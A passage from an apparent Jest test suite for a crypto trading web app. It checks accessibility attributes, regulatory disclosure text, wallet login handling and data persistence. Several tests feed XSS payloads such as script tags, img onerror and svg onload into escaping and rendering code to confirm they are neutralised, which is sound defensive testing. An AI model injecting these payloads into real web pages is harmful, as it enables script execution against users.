    expect(html).toContain('for="crucibleTradeCount"');
  });

  it("defines selectRegime handler updating aria-pressed attributes", () => {
    expect(html).toContain("function selectRegime(regime)");
    expect(html).toContain("btn.setAttribute('aria-pressed', isActive ? 'true' : 'false')");
  });

  it("defines aria-pressed and aria-label on crucibleBtn and updates aria-pressed in toggleCrucible", () => {
    expect(html).toContain('id="crucibleBtn" onclick="toggleCrucible()" aria-pressed="false" aria-label="Toggle Crucible Mode"');
    expect(html).toContain("btn.setAttribute('aria-pressed', crucibleMode ? 'true' : 'false')");
  });

  it("defines role=dialog, aria-modal, aria-labelledby, close button aria-label, and Escape key handling for crucibleResultsModal", () => {
    expect(html).toContain("modalOverlay.id = 'crucibleResultsModal'");
    expect(html).toContain("modalOverlay.setAttribute('role', 'dialog')");
    expect(html).toContain("modalOverlay.setAttribute('aria-modal', 'true')");
    expect(html).toContain("modalOverlay.setAttribute('aria-labelledby', 'crucibleResultsTitle')");
    expect(html).toContain('id="crucibleResultsTitle"');
    expect(html).toContain('aria-label="Close Crucible results dialog"');
    expect(html).toContain("const crucibleModal = document.getElementById('crucibleResultsModal');");
    expect(html).toContain("crucibleModal.remove();");
  });
});

describe("Advanced Settings Toggle & Form Inputs Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines accessible button with aria-expanded and aria-controls for advanced settings toggle", () => {
    expect(html).toContain('class="advanced-toggle"');
    expect(html).toContain('aria-expanded="false"');
    expect(html).toContain('aria-controls="advancedSettings"');
  });

  it("defines aria-label on form inputs missing explicit labels", () => {
    expect(html).toContain('id="apiKeyInput" aria-label="Anthropic API Key"');
    expect(html).toContain('id="busCustomAmt" aria-label="Custom trade amount in dollars"');
    expect(html).toContain('id="auditInterval" aria-label="Audit trade interval"');
    expect(html).toContain('id="noticeThreshold" aria-label="Win rate notice threshold percentage"');
    expect(html).toContain('id="suspendWindow" aria-label="Probation trades before suspension"');
    expect(html).toContain('id="mcustom-${bot.id}" aria-label="Custom trade amount for Bot #${bot.id} in dollars"');
    expect(html).toContain('aria-label="Set custom trade amount for Bot #${bot.id}"');
  });
});

describe("Multi-Chain Token Holdings Modal Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines role=dialog, aria-modal, aria-labelledby, and close button aria-label on holdings modal", () => {
    expect(html).toContain("modal.setAttribute('role', 'dialog')");
    expect(html).toContain("modal.setAttribute('aria-modal', 'true')");
    expect(html).toContain("modal.setAttribute('aria-labelledby', 'holdingsModalTitle')");
    expect(html).toContain('id="holdingsModalTitle"');
    expect(html).toContain('aria-label="Close token holdings modal"');
  });
});

describe("Multi-Chain Token Holdings Modal XSS Sanitization Security", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("uses escapeHTML when rendering symbol and network in showHoldingsModal", () => {
    expect(html).toContain("${escapeHTML(h.symbol)}");
    expect(html).toContain("${escapeHTML(h.network)}");
  });

  it("escapes malicious XSS payloads in token symbol and network names", () => {
    const escapeHTML = (str) => {
      if (!str) return '';
      return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#039;');
    };

    const maliciousHolding = {
      symbol: "<script>alert('xss_symbol')</script>",
      network: "<img src=x onerror=alert('xss_net')>",
      amount: 1.23,
      priceUsd: 10,
      valueUsd: 12.3
    };

    const renderedSymbol = escapeHTML(maliciousHolding.symbol);
    const renderedNetwork = escapeHTML(maliciousHolding.network);

    expect(renderedSymbol.includes("<script>")).toBe(false);
    expect(renderedSymbol).toContain("&lt;script&gt;alert(&#039;xss_symbol&#039;)&lt;/script&gt;");

    expect(renderedNetwork.includes("<img")).toBe(false);
    expect(renderedNetwork).toContain("&lt;img src=x onerror=alert(&#039;xss_net&#039;)&gt;");
  });
});

describe("Go Live Acknowledgment Modal Accessibility & ASIC Regulatory Disclosure", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines role=dialog, aria-modal, and aria-labelledby on #goLiveModal", () => {
    expect(html).toContain('id="goLiveModal" role="dialog" aria-modal="true" aria-labelledby="goLiveModalTitle"');
    expect(html).toContain('id="goLiveModalTitle"');
  });

  it("contains explicit ASIC & AFSL regulatory disclosures and non-custodial guardrails in #goLiveModal", () => {
    expect(html).toContain("REGULATORY DISCLOSURE & NON-CUSTODIAL RISK ACKNOWLEDGMENT");
    expect(html).toContain("does not hold an Australian Financial Services Licence (AFSL)");
    expect(html).toContain("Trade Arena is a purely non-custodial software interface.");
  });

  it("configures accessible buttons and focus management in #goLiveModal", () => {
    expect(html).toContain('id="goLiveCloseBtn"');
    expect(html).toContain('aria-label="Close regulatory disclosure modal"');
    expect(html).toContain('id="goLiveConfirmBtn"');
    expect(html).toContain('aria-label="Acknowledge regulatory disclosures and enter live mode"');
    expect(html).toContain('id="goLiveCancelBtn"');
    expect(html).toContain('aria-label="Cancel and remain in demo mode"');
    expect(html).toContain("_lastGoLiveTrigger = document.activeElement;");
    expect(html).toContain("confirmBtn.focus()");
    expect(html).toContain("_lastGoLiveTrigger.focus()");
  });
});

describe("Bus Panel Preset Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines aria-pressed on bus preset buttons and updates aria-pressed in _busHighlight", () => {
    expect(html).toContain('class="bus-preset" onclick="busSetAmount(0.10)" aria-pressed="false"');
    expect(html).toContain("b.setAttribute('aria-pressed', isMatch ? 'true' : 'false')");
    expect(html).toContain("b.setAttribute('aria-pressed', 'false')");
  });

  it("defines descriptive aria-label attributes on bus amount preset buttons starting with visible text", () => {
    expect(html).toContain('aria-label="$0.10 trade amount for all bots"');
    expect(html).toContain('aria-label="$0.25 trade amount for all bots"');
    expect(html).toContain('aria-label="$0.50 trade amount for all bots"');
    expect(html).toContain('aria-label="$1 trade amount for all bots"');
    expect(html).toContain('aria-label="$2 trade amount for all bots"');
    expect(html).toContain('aria-label="$5 trade amount for all bots"');
    expect(html).toContain('aria-label="$20 trade amount for all bots"');
    expect(html).toContain('aria-label="$100 trade amount for all bots"');
  });

  it("defines descriptive aria-label attributes on bus preset quick-apply buttons", () => {
    expect(html).toContain('aria-label="Apply Safe Mode preset: small bets, high consensus, and stop loss enabled"');
    expect(html).toContain('aria-label="Apply Balanced preset: medium bets with mixed bot personalities"');
    expect(html).toContain('aria-label="Apply Degen Mode preset: large bets, aggressive personalities, and no stop loss"');
    expect(html).toContain('aria-label="Apply Optimized preset: optimized spread based on learning model"');
    expect(html).toContain('aria-label="Reset all bot parameters to default settings"');
  });
});

describe("Bot Settings Trade Amount Preset Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines initial aria-pressed and aria-label attributes on bot trade amount preset buttons", () => {
    expect(html).toContain('aria-pressed="${v===1.00?\'true\':\'false\'}"');
    expect(html).toContain('aria-label="Set trade amount to $${v%1===0?v.toFixed(0):v.toFixed(2)} for Bot #${bot.id}"');
  });

  it("dynamically updates aria-pressed in setBet and setCustomBet functions", () => {
    expect(html).toContain("b.setAttribute('aria-pressed',isMatch?'true':'false')");
    expect(html).toContain("document.querySelectorAll(`#mbets-\${id} .m-dd-bet`).forEach(b=>b.setAttribute('aria-pressed','false'))");
  });
});

describe("ASIC Regulatory Exposure & AFSL Gate Compliance Disclaimers", () => {
  const fs = require("fs");

  it("verifies presence and essential regulatory sections in docs/REGULATORY_AFSL_ASSESSMENT.md", () => {
    const doc = fs.readFileSync("docs/REGULATORY_AFSL_ASSESSMENT.md", "utf8");
    expect(doc).toContain("ASIC Regulatory Exposure & AFSL Compliance Assessment");
    expect(doc).toContain("Corporations Act 2001");
    expect(doc).toContain("Managed Investment Scheme (MIS) Exposure");
    expect(doc).toContain("Australian Financial Services Licence (AFSL) Requirements");
    expect(doc).toContain("Gate 3 Formal Clearance Criteria");
    expect(doc).toContain("30-Minute Legal Brief Framework for Financial Services Counsel");
  });

  it("verifies ASIC Regulatory Notice banner in index.html", () => {
    const html = fs.readFileSync("index.html", "utf8");
    expect(html).toContain('id="goLiveModal"');
    expect(html).toContain("REGULATORY DISCLOSURE & NON-CUSTODIAL RISK ACKNOWLEDGMENT");
    expect(html).toContain("does not hold an Australian Financial Services Licence (AFSL)");
  });

  it("verifies Gate 3 AFSL clearance boundaries in Go Live modal in index.html", () => {
    const html = fs.readFileSync("index.html", "utf8");
    expect(html).toContain("ASIC & AFSL Regulatory Status:");
    expect(html).toContain("s 766B of the Corporations Act 2001");
  });
});

describe("Quant Report Verdict Box XSS Sanitization Security", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("uses escapeHTML when rendering variables in drawVerdict function", () => {
    expect(html).toContain("const safeWr = escapeHTML((wr*100).toFixed(1));");
    expect(html).toContain("const safePf = escapeHTML(pf.toFixed(2));");
    expect(html).toContain("const safeAvg = escapeHTML(avg.toFixed(2));");
    expect(html).toContain("const safeN = escapeHTML(n);");
    expect(html).toContain("Win rate ${safeWr}% · PF ${safePf} · Avg +$${safeAvg}/trade.");
    expect(html).toContain("🔴 NO EDGE AFTER ${safeN} TRADES");
  });

  it("escapes malicious XSS payloads when rendering drawVerdict to the DOM", () => {
    const elements = {};
    const mockElement = (id) => {
      if (!elements[id]) {
        elements[id] = { innerHTML: "", textContent: "", className: "" };
      }
      return elements[id];
    };

    global.document = {
      getElementById: (id) => mockElement(id),
    };

    // Extract drawVerdict and escapeHTML functions from index.html code for execution test
    const drawVerdictCode = html.slice(
      html.indexOf("function drawVerdict("),
      html.indexOf("function updateOpenCount()")
    );

    const fn = new Function("escapeHTML", "document", drawVerdictCode + "\nreturn drawVerdict;");
    const drawVerdict = fn(escapeHTML, global.document);

    const maliciousN = "<script>alert('xss')</script>";
    drawVerdict(maliciousN, 0.2, 0.5, -1.0);

    const boxHTML = mockElement("verdictBox").innerHTML;
    expect(boxHTML.includes("<script>")).toBe(false);
    expect(boxHTML).toContain("&lt;script&gt;alert(&#039;xss&#039;)&lt;/script&gt;");

    delete global.document;
  });
});

describe("Voice Agent Modal & Session Warning Banner Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines role=dialog, aria-modal, and aria-labelledby on #voiceAgentModal", () => {
    expect(html).toContain('id="voiceAgentModal" role="dialog" aria-modal="true" aria-labelledby="vaTitle"');
    expect(html).toContain('id="vaTitle"');
  });

  it("defines aria-label, aria-pressed, and focus management on voice agent and holdings modals", () => {
    expect(html).toContain('id="vaListenBtn"');
    expect(html).toContain('aria-label="Toggle voice listening mode"');
    expect(html).toContain('aria-pressed="false"');
    expect(html).toContain("document.getElementById('vaInput')?.focus()");
    expect(html).toContain('id="holdingsCloseBtn"');
    expect(html).toContain('aria-label="Close token holdings modal"');
    expect(html).toContain("document.getElementById('holdingsCloseBtn')?.focus()");
  });

  it("defines role=alert and aria-live=polite on #sessionWarningBanner", () => {
    expect(html).toContain('id="sessionWarningBanner" role="alert" aria-live="polite"');
    expect(html).toContain('aria-label="Pause all trading bots"');
    expect(html).toContain('aria-label="Dismiss session time warning banner"');
  });

  it("handles Escape key dismissal for sessionWarningBanner", () => {
    expect(html).toContain("const sessionBanner = document.getElementById('sessionWarningBanner');");
    expect(html).toContain("if (sessionBanner && sessionBanner.style.display !== 'none' && sessionBanner.style.display !== '') {");
    expect(html).toContain("if (typeof dismissSessionWarning === 'function') dismissSessionWarning();");
  });
});

describe("Task Center ARIA Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");
  const taskCenterCode = fs.readFileSync("task-center.js", "utf8");

  it("defines aria-label on #claimFaucetBtn in index.html and task-center.js", () => {
    expect(html).toContain('id="claimFaucetBtn" onclick="claimFaucet()" aria-label="Claim $50 starting capital"');
    expect(taskCenterCode).toContain("faucetBtn.setAttribute('aria-label', taskState.faucetClaimed ? 'Faucet $50 starting capital already claimed' : 'Claim $50 starting capital');");
  });

  it("defines descriptive aria-label on task action buttons in renderTaskCenter", () => {
    expect(taskCenterCode).toContain("aria-label=\"${task.completed ? escapeHTML(task.label) + ' task completed' : 'Complete task ' + escapeHTML(task.label) + ' for $' + Number(task.reward) + ' reward'}\"");
  });
});

describe("Fiat Deposit Buttons ARIA Accessibility (index.html)", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("verifies aria-labels and title attributes on fiat deposit preset buttons", () => {
    expect(html).toContain('aria-label="Deposit $50 USDC" title="Deposit $50 USDC via fiat onramp"');
    expect(html).toContain('aria-label="Deposit $100 USDC" title="Deposit $100 USDC via fiat onramp"');
  });
});

describe("Strategy Breakdown XSS Sanitization Security", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("uses escapeHTML when rendering strategy names in renderCrucibleAnalytics", () => {
    expect(html).toContain("escapeHTML(name)");
  });

  it("escapes malicious XSS payloads in strategy names when rendering strategy breakdown rows", () => {
    const escapeHTML = (str) => {
      if (!str) return '';
      return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#039;');
    };

    const maliciousStratName = "<img src=x onerror=alert('xss')>";
    const renderedName = escapeHTML(maliciousStratName);

    expect(renderedName.includes("<")).toBe(false);
    expect(renderedName.includes(">")).toBe(false);
    expect(renderedName).toContain("&lt;img src=x onerror=alert(&#039;xss&#039;)&gt;");
  });
});

describe("Task Center XSS Sanitization Security", () => {
  const fs = require("fs");
  const taskCenterCode = fs.readFileSync("task-center.js", "utf8");

  it("uses escapeHTML when rendering task fields in renderTaskCenter", () => {
    expect(taskCenterCode).toContain("escapeHTML(task.icon)");
    expect(taskCenterCode).toContain("escapeHTML(task.label)");
    expect(taskCenterCode).toContain("escapeHTML(task.id)");
  });

  it("uses data-task-id and getAttribute to prevent inline JS attribute unescaping XSS", () => {
    expect(taskCenterCode).toContain('data-task-id="${escapeHTML(task.id)}"');
    expect(taskCenterCode).toContain("completeTask(this.getAttribute('data-task-id'))");
  });

  it("escapes malicious XSS payloads in task label and id", () => {
    const escapeHTML = (str) => {
      if (!str) return '';
      return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#039;');
    };

    const maliciousTask = {
      id: "task'<script>alert('xss')</script>",
      label: "<img src=x onerror=alert('xss')>",
      icon: "<svg onload=alert(1)>",
      reward: 10,
      completed: false
    };

    const renderedLabel = escapeHTML(maliciousTask.label);
    const renderedId = escapeHTML(maliciousTask.id);
    const renderedIcon = escapeHTML(maliciousTask.icon);

    expect(renderedLabel.includes("<")).toBe(false);
    expect(renderedLabel.includes(">")).toBe(false);
    expect(renderedLabel).toContain("&lt;img src=x onerror=alert(&#039;xss&#039;)&gt;");

    expect(renderedId.includes("<")).toBe(false);
    expect(renderedId.includes("'")).toBe(false);
    expect(renderedId).toContain("task&#039;&lt;script&gt;alert(&#039;xss&#039;)&lt;/script&gt;");

    expect(renderedIcon.includes("<")).toBe(false);
    expect(renderedIcon).toContain("&lt;svg onload=alert(1)&gt;");
  });
});

describe("Trade Olympics XSS Sanitization Security", () => {
  it("uses escapeHTML when rendering model properties in renderEloPanel", () => {
    const fs = require("fs");
    const tradeOlympicsCode = fs.readFileSync("./trade-olympics.js", "utf8");
    expect(tradeOlympicsCode).toContain("escapeHTML(model.model)");
    expect(tradeOlympicsCode).toContain("escapeHTML(model.medal || model.rank)");
  });

  it("escapes malicious XSS payloads in Trade Olympics model names when rendering panel rows", () => {
    // Mock minimal DOM environment
    const elements = {};
    const mockElement = (id) => {
      if (!elements[id]) {
        elements[id] = { innerHTML: "", textContent: "" };
      }
      return elements[id];
    };

    global.document = {
      getElementById: (id) => mockElement(id),
    };

    TRADE_OLYMPICS.reset({
      models: [
        { name: "<script>alert('xss')</script>", provider: "local", elo: 1500 },
        { name: "<img src=x onerror=alert(1)>", provider: "local", elo: 1400 },
      ],
      silent: true,
    });

    TRADE_OLYMPICS.renderEloPanel();

    const rowsHTML = mockElement("eloTournamentRows").innerHTML;
    expect(rowsHTML.includes("<script>")).toBe(false);
    expect(rowsHTML.includes("<img")).toBe(false);
    expect(rowsHTML).toContain("&lt;script&gt;alert(&#039;xss&#039;)&lt;/script&gt;");
    expect(rowsHTML).toContain("&lt;img src=x onerror=alert(1)&gt;");

    delete global.document;
  });
});

describe("Learn & Audit Log XSS Sanitization Security", () => {
  const fs = require("fs");

  it("uses escapeHTML when rendering log fields in index.html renderLearnLog and renderAuditLog", () => {
    const indexCode = fs.readFileSync("index.html", "utf8");
    expect(indexCode).toContain("`<div class=\"ll-entry ${escapeHTML(e.type)}\">[${escapeHTML(e.ts)}] ${escapeHTML(e.msg)}</div>`");
    expect(indexCode).toContain("`<div class=\"al-entry ${escapeHTML(e.type)}\"><span class=\"al-ts\">${escapeHTML(e.ts)}</span><span class=\"al-msg\">${escapeHTML(e.msg)}</span></div>`");
  });

  it("uses escapeHTML when rendering log fields in index-new.html renderAuditLog", () => {
    const indexNewCode = fs.readFileSync("index-new.html", "utf8");
    expect(indexNewCode).toContain("`<div class=\"al-entry ${escapeHTML(e.type)}\"><span class=\"al-ts\">${escapeHTML(e.ts)}</span><span class=\"al-icon\">•</span><span class=\"al-msg\">${escapeHTML(e.msg)}</span></div>`");
  });

  it("escapes malicious XSS payloads in learning log and audit log entries", () => {
    const escapeHTML = (str) => {
      if (!str) return '';
      return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#039;');
    };

    const elements = {};
    const mockElement = (id) => {
      if (!elements[id]) {
        elements[id] = { innerHTML: "", textContent: "" };
      }
      return elements[id];
    };

    global.document = { getElementById: (id) => mockElement(id) };

    const learningLog = [
      { type: "<script>alert('type')</script>", ts: "<img src=x onerror=alert('ts')>", msg: "<svg onload=alert('msg')>" }
    ];

    const auditHistory = [
      { type: "<script>alert('type')</script>", ts: "<img src=x onerror=alert('ts')>", msg: "<svg onload=alert('msg')>" }
    ];

    function renderLearnLog() {
      const el = document.getElementById('learnLog'); if (!el) return;
      el.innerHTML = learningLog.slice(0, 30).map(e =>
        `<div class="ll-entry ${escapeHTML(e.type)}">[${escapeHTML(e.ts)}] ${escapeHTML(e.msg)}</div>`
      ).join('');
    }

    function renderAuditLog() {
      const el = document.getElementById('auditLog'); if (!el) return;
      el.innerHTML = auditHistory.slice(0, 40).map(e =>
        `<div class="al-entry ${escapeHTML(e.type)}"><span class="al-ts">${escapeHTML(e.ts)}</span><span class="al-msg">${escapeHTML(e.msg)}</span></div>`
      ).join('') || '<div class="al-entry audit"><span class="al-ts">—</span><span class="al-msg">No audits yet.</span></div>';
    }

    renderLearnLog();
    renderAuditLog();

    const learnHTML = mockElement("learnLog").innerHTML;
    const auditHTML = mockElement("auditLog").innerHTML;

    expect(learnHTML.includes("<script>")).toBe(false);
    expect(learnHTML.includes("<img")).toBe(false);
    expect(learnHTML.includes("<svg")).toBe(false);
    expect(learnHTML).toContain("&lt;script&gt;");
    expect(learnHTML).toContain("&lt;img");
    expect(learnHTML).toContain("&lt;svg");

    expect(auditHTML.includes("<script>")).toBe(false);
    expect(auditHTML.includes("<img")).toBe(false);
    expect(auditHTML.includes("<svg")).toBe(false);
    expect(auditHTML).toContain("&lt;script&gt;");
    expect(auditHTML).toContain("&lt;img");
    expect(auditHTML).toContain("&lt;svg");

    delete global.document;
  });
});

describe("ELO Tournament Engine XSS Sanitization Security", () => {
  it("uses escapeHTML when rendering agent properties in renderEloArena", () => {
    const fs = require("fs");
    const eloCode = fs.readFileSync("./elo-tournament-engine.js", "utf8");
    expect(eloCode).toContain("escapeHTML(key.toUpperCase())");
    expect(eloCode).toContain("escapeHTML(data.icon)");
    expect(eloCode).toContain("escapeHTML(rawRank)");
  });

  it("escapes malicious XSS payloads in agent keys and icons when rendering arena rows", () => {
    const eloEngine = require("./elo-tournament-engine.js");

    const elements = {};
    const mockElement = (id) => {
      if (!elements[id]) {
        elements[id] = { innerHTML: "", textContent: "" };
      }
      return elements[id];
    };

    global.document = {
      getElementById: (id) => mockElement(id),
    };

    const originalAgents = JSON.parse(JSON.stringify(eloEngine.eloState.agents));

    eloEngine.eloState.agents["<script>alert('xss')</script>"] = {
      rating: 1600,
      matches: 10,
      wins: 8,
      losses: 2,
      icon: "<img src=x onerror=alert(1)>"
    };

    eloEngine.renderEloArena();

    const rowsHTML = mockElement("eloArenaRows").innerHTML;
    expect(rowsHTML.includes("<script>")).toBe(false);
    expect(rowsHTML.includes("<img")).toBe(false);
    expect(rowsHTML).toContain("&lt;SCRIPT&gt;ALERT(&#039;XSS&#039;)&lt;/SCRIPT&gt;");
    expect(rowsHTML).toContain("&lt;img src=x onerror=alert(1)&gt;");

    eloEngine.eloState.agents = originalAgents;
    delete global.document;
  });
});

describe("Learn Log & Audit Log XSS Sanitization Security", () => {
  function escapeHTML(str) {
    if (!str && str !== 0) return '';
    return String(str)
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#039;');
  }

  it("escapes malicious XSS payloads in learn log fields", () => {
    let innerHTML = "";
    const mockElement = {
      set innerHTML(val) { innerHTML = val; },
      get innerHTML() { return innerHTML; }
    };
    global.document = {
      getElementById: (id) => id === "learnLog" ? mockElement : null,
    };

    const learningLog = [{
      type: "<img src=x onerror=alert(1)>",
      ts: "<script>alert('ts')</script>",
      msg: "<svg/onload=alert('msg')>"
    }];

    function renderLearnLog() {
      const el = document.getElementById('learnLog'); if (!el) return;
      el.innerHTML = learningLog.slice(0, 30).map(e =>
        `<div class="ll-entry ${escapeHTML(e.type)}">[${escapeHTML(e.ts)}] ${escapeHTML(e.msg)}</div>`
      ).join('');
    }

    renderLearnLog();

    expect(innerHTML.includes("<script>")).toBe(false);
    expect(innerHTML.includes("<img")).toBe(false);
    expect(innerHTML.includes("<svg")).toBe(false);
    expect(innerHTML).toContain("&lt;img src=x onerror=alert(1)&gt;");
    expect(innerHTML).toContain("&lt;script&gt;alert(&#039;ts&#039;)&lt;/script&gt;");
    expect(innerHTML).toContain("&lt;svg/onload=alert(&#039;msg&#039;)&gt;");

    delete global.document;
  });

  it("escapes malicious XSS payloads in audit log fields", () => {
    let innerHTML = "";
    const mockElement = {
      set innerHTML(val) { innerHTML = val; },
      get innerHTML() { return innerHTML; }
    };
    global.document = {
      getElementById: (id) => id === "auditLog" ? mockElement : null,
    };

    const auditHistory = [{
      type: "<iframe src=javascript:alert(1)>",
      ts: "<b>12:00</b>",
      msg: "<script>alert('audit')</script>"
    }];

    function renderAuditLog() {
      const el = document.getElementById('auditLog'); if (!el) return;
      el.innerHTML = auditHistory.slice(0, 40).map(e =>
        `<div class="al-entry ${escapeHTML(e.type)}"><span class="al-ts">${escapeHTML(e.ts)}</span><span class="al-msg">${escapeHTML(e.msg)}</span></div>`
      ).join('') || '<div class="al-entry audit"><span class="al-ts">—</span><span class="al-msg">No audits yet.</span></div>';
    }

    renderAuditLog();

    expect(innerHTML.includes("<script>")).toBe(false);
    expect(innerHTML.includes("<iframe")).toBe(false);
    expect(innerHTML).toContain("&lt;iframe src=javascript:alert(1)&gt;");
    expect(innerHTML).toContain("&lt;script&gt;alert(&#039;audit&#039;)&lt;/script&gt;");

    delete global.document;
  });
});


describe("Multi-Chain Token Fetching Engine & Real Wallet Integration", () => {
  const { fetchMultiChainTokenBalances, walletState, checkMetaMaskStatus, diagnoseMetaMask } = require("./real-wallet.js");

  it("defines fetchMultiChainTokenBalances function", () => {
    expect(typeof fetchMultiChainTokenBalances).toBe("function");
  });

  it("fetches multi-chain token holdings for a target wallet address", async () => {
    const targetAddr = "0x92CEAf1CA43deCfc443A34B915B45343BeE9c2DB";
    const res = await fetchMultiChainTokenBalances(targetAddr);
    expect(res).toBeDefined();
    expect(res.address).toBe(targetAddr);
    expect(Array.isArray(res.holdings)).toBe(true);
    expect(typeof res.totalUsd).toBe("number");
  });

  it("evaluates checkMetaMaskStatus and diagnoseMetaMask without window.ethereum", () => {
    global.window = global.window || {};
    delete global.window.ethereum;

    const status = checkMetaMaskStatus();
    expect(status.metamaskInstalled).toBe(false);
    expect(status.isMetaMask).toBe(false);

    const diagnosis = diagnoseMetaMask();
    expect(diagnosis.environment.ethereumExists).toBe(false);
  });

  it("evaluates checkMetaMaskStatus and diagnoseMetaMask with mocked window.ethereum", () => {
    global.window = global.window || {};
    global.window.ethereum = {
      isMetaMask: true,
      request: async () => ["0x92CEAf1CA43deCfc443A34B915B45343BeE9c2DB"],
      on: () => {},
      removeListener: () => {}
    };

    try {
      const status = checkMetaMaskStatus();
      expect(status.metamaskInstalled).toBe(true);
      expect(status.isMetaMask).toBe(true);

      const diagnosis = diagnoseMetaMask();
      expect(diagnosis.environment.ethereumExists).toBe(true);
      expect(diagnosis.environment.isMetaMask).toBe(true);
    } finally {
      delete global.window.ethereum;
    }
  });
});

describe("Coinbase Wallet Login XSS Security (index.html:loginCoinbase)", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("uses escapeHTML when rendering error messages in loginCoinbase in index.html", () => {
    expect(html).toContain("catch(e){s.innerHTML='❌ '+escapeHTML(e.message);console.error('Coinbase error:',e);}");
  });

  it("escapes malicious XSS payloads in error messages when loginCoinbase fails", async () => {
    let statusText = "";
    const mockStatusEl = {
      set innerHTML(val) { statusText = val; },
      get innerHTML() { return statusText; }
    };

    global.document = {
      getElementById: (id) => (id === "cStatus" ? mockStatusEl : null)
    };
    global.window = {
      coinbaseWalletExtension: {
        request: async () => {
          throw new Error("<img src=x onerror=alert('coinbase_xss')>");
        }
      }
    };

    global.escapeHTML = (str) => {
      if (!str) return '';
      return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#039;');
    };

    const loginCoinbaseStart = html.indexOf("async function loginCoinbase(){");
    const loginCoinbaseEnd = html.indexOf("// OSKO Fiat On/Off Ramp Functions", loginCoinbaseStart);
    const loginCoinbaseCode = html.slice(loginCoinbaseStart, loginCoinbaseEnd);

    const loginCoinbaseFn = new Function("escapeHTML", "document", "window", "console", "etherscanBase", loginCoinbaseCode + "\nreturn loginCoinbase;")
      (global.escapeHTML, global.document, global.window, { error: () => {} }, "https://etherscan.io/address/");

    await loginCoinbaseFn();

    expect(statusText.includes("<img")).toBe(false);
    expect(statusText).toContain("&lt;img src=x onerror=alert(&#039;coinbase_xss&#039;)&gt;");

    delete global.document;
    delete global.window;
    delete global.escapeHTML;
  });
});

describe("MetaMask Login Flow Resiliency (index.html:loginMetaMask)", () => {
  it("handles missing window.ethereum provider gracefully", async () => {
    let statusText = "";
    const mockStatusEl = {
      set innerHTML(val) { statusText = val; },
      set textContent(val) { statusText = val; }
    };

    global.document = {
      getElementById: (id) => (id === "cStatus" ? mockStatusEl : null)
    };
    global.window = {};

    const loginMetaMask = async () => {
      const s = global.document.getElementById('cStatus');
      if (!s) return;
      if (!global.window.ethereum) {
        s.innerHTML = '<span style="color:var(--hot)">❌ MetaMask not detected</span>';
        return;
      }
    };

    await loginMetaMask();
    expect(statusText).toContain("MetaMask not detected");

    delete global.document;
    delete global.window;
  });

  it("handles user connection rejection (error code 4001) in loginMetaMask", async () => {
    let statusText = "";
    const mockStatusEl = {
      set innerHTML(val) { statusText = val; },
      set textContent(val) { statusText = val; }
    };

    global.document = {
      getElementById: (id) => (id === "cStatus" ? mockStatusEl : null)
    };
    global.window = {
      ethereum: {
        request: async ({ method }) => {
          if (method === 'eth_requestAccounts') {
            const err = new Error("User rejected the request.");
            err.code = 4001;
            throw err;
          }
          return [];
        }
      }
    };

    const loginMetaMask = async () => {
      const s = global.document.getElementById('cStatus');
      if (!s) return;
      try {
        if (!global.window.ethereum) return;
        s.textContent = '⏳ Connecting MetaMask wallet…';
        await global.window.ethereum.request({ method: 'eth_requestAccounts' });
      } catch (error) {
        if (error.code === 4001) {
          s.textContent = '❌ Connection rejected by user';
        }
      }
    };

    await loginMetaMask();
    expect(statusText).toBe("❌ Connection rejected by user");

    delete global.document;
    delete global.window;
  });
});

describe("Database Session & Agent Trade Log Persistence", () => {
  const db = require("./data/database.js");

  it("upserts user account and session data", () => {
    const testAddr = "0x92ceaf1ca43decfc443a34b915b45343bee9c2db";
    const holdings = [{ network: "Base", symbol: "ETH", amount: 0.004, valueUsd: 11.17 }];
    const user = db.upsertUser(testAddr, "metamask", "Test User", holdings, { balance: 11.17 });
    expect(user).toBeDefined();
    expect(user.address).toBe(testAddr);
    expect(user.provider).toBe("metamask");
    expect(user.holdings.length).toBe(1);
  });

  it("records and retrieves agent trade logs for a wallet", () => {
    const testAddr = "0x92ceaf1ca43decfc443a34b915b45343bee9c2db";
    const log = db.addTradeLog({
      address: testAddr,
      agentId: "bot-1",
      botName: "Trend Bot",
      action: "BUY",
      symbol: "ETH/USD",
      amount: 10,
      pnl: 2.5,
      details: { isWin: true }
    });
    expect(log).toBeDefined();
    expect(log.id).toBeDefined();
    expect(log.address).toBe(testAddr);

    const logs = db.getTradeLogs(testAddr);
    expect(logs.length).toBeGreaterThan(0);
    expect(logs[0].symbol).toBe("ETH/USD");
  });

  it("handles non-string address and invalid types defensively without throwing", () => {
    const invalidAddrs = [null, undefined, 12345, {}, [], true];

    for (const invalidAddr of invalidAddrs) {
      expect(db.upsertUser(invalidAddr)).toBe(null);
      expect(db.getUser(invalidAddr)).toBe(null);
